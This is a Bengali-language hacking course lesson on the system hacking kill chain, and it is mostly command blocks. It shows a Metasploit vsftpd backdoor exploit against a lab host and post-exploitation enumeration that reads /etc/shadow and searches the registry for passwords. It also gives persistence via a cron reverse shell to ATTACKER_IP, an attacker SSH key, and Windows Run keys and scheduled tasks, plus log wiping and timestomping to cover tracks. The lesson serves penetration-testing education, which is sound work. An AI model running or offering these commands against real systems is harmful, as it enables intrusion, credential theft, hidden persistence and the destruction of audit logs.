# ক্লাস ২৩: সিস্টেম হ্যাকিং মেথডলজি ও Kill Chain 💻

## 📌 এই ক্লাসে যা শিখবেন

- সিস্টেম হ্যাকিং মেথডলজি
- Initial Access পদ্ধতি
- Exploitation ধাপ
- Maintaining Access
- Clearing Tracks

---

## ১. সিস্টেম হ্যাকিং ফেজ

```
Phase 1: Reconnaissance → তথ্য সংগ্রহ (ক্লাস ১৪ এ শিখেছি)
Phase 2: Scanning → পোর্ট, সার্ভিস, ভালনারেবিলিটি স্ক্যান
Phase 3: Gaining Access → Exploit চালিয়ে সিস্টেমে প্রবেশ
Phase 4: Maintaining Access → Backdoor, Persistence
Phase 5: Clearing Tracks → লগ মুছে ফেলা
```

---

## ২. Initial Access পদ্ধতি

```
বাইরে থেকে সিস্টেমে প্রবেশের উপায়:
├── Exploit public-facing application (ওয়েব অ্যাপ exploit)
├── Phishing (ইমেইল দিয়ে ম্যালওয়্যার পাঠানো)
├── Brute Force (পাসওয়ার্ড অনুমান)
├── Default Credentials (ডিফল্ট পাসওয়ার্ড)
├── Supply Chain Attack (সফটওয়্যার সাপ্লাই চেইন)
├── Drive-by Compromise (ম্যালিশাস ওয়েবসাইট)
├── Removable Media (USB drop)
└── Valid Accounts (চুরি করা credentials)
```

---

## ৩. Exploitation Example — Metasploitable

```bash
# Step 1: স্ক্যান
nmap -sV -sC -A 192.168.56.102

# Step 2: Vulnerable service খুঁজুন
# vsftpd 2.3.4 → Backdoor command execution

# Step 3: Exploit
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
exploit

# Step 4: Root shell!
whoami
# root

# Step 5: তথ্য সংগ্রহ
cat /etc/passwd
cat /etc/shadow
ifconfig
uname -a
```

---

## ৪. Post-Exploitation — তথ্য সংগ্রহ

```bash
# Linux
whoami && id
hostname
cat /etc/os-release
uname -a
ip addr show
cat /etc/passwd
cat /etc/shadow
cat /etc/crontab
find / -perm -4000 2>/dev/null    # SUID files
sudo -l                           # sudo privileges
ls -la /home/
history

# Windows
whoami /all
systeminfo
ipconfig /all
net user
net localgroup Administrators
dir C:\Users
type C:\Users\*\Desktop\*.txt
reg query HKLM /f password /t REG_SZ /s  # Registry password search
```

---

## ৫. Maintaining Access (Persistence)

```bash
# Linux Backdoor
# Cron job
echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'" | crontab -

# SSH key
mkdir /root/.ssh
echo "ssh-rsa AAAA... attacker@kali" >> /root/.ssh/authorized_keys

# Windows Persistence
# Registry Run key
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v backdoor /t REG_SZ /d "C:\backdoor.exe"

# Scheduled Task
schtasks /create /tn "SystemUpdate" /tr "C:\backdoor.exe" /sc onlogon
```

---

## ৬. Covering Tracks

```bash
# Linux
# Log ক্লিয়ার
echo "" > /var/log/auth.log
echo "" > /var/log/syslog
history -c
export HISTSIZE=0

# Bash history বন্ধ
unset HISTFILE

# Timestomp (ফাইল timestamp পরিবর্তন)
touch -r /etc/passwd backdoor.sh

# Windows
# Event log clear
wevtutil cl System
wevtutil cl Security
wevtutil cl Application
```

---

## ✅ চেকলিস্ট

- [ ] সিস্টেম হ্যাকিং মেথডলজি বুঝি
- [ ] Metasploit দিয়ে exploit চালাতে পারি
- [ ] Post-exploitation তথ্য সংগ্রহ করতে পারি
- [ ] Persistence techniques জানি
- [ ] Track covering বুঝি

---

[⬅️ আগের ক্লাস](class-22.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২৪ — পাসওয়ার্ড ক্র্যাকিং](class-24.md)
